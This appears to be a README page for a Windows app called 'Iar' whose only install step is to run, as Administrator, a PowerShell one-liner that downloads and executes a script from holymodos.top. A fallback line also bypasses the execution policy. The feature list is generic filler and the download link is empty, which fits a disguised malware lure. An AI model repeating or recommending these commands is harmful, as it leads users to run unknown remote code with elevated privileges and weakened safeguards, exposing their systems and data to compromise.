# Iar Windows Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-Iar-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download Iar">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Iar features on Windows desktop
- Install and configure Iar for daily use
- Import, edit, and export with Iar tools
- Tune settings and profiles inside Iar
- Integrate Iar into your existing workflow

## License

MIT. See `LICENSE.txt`.
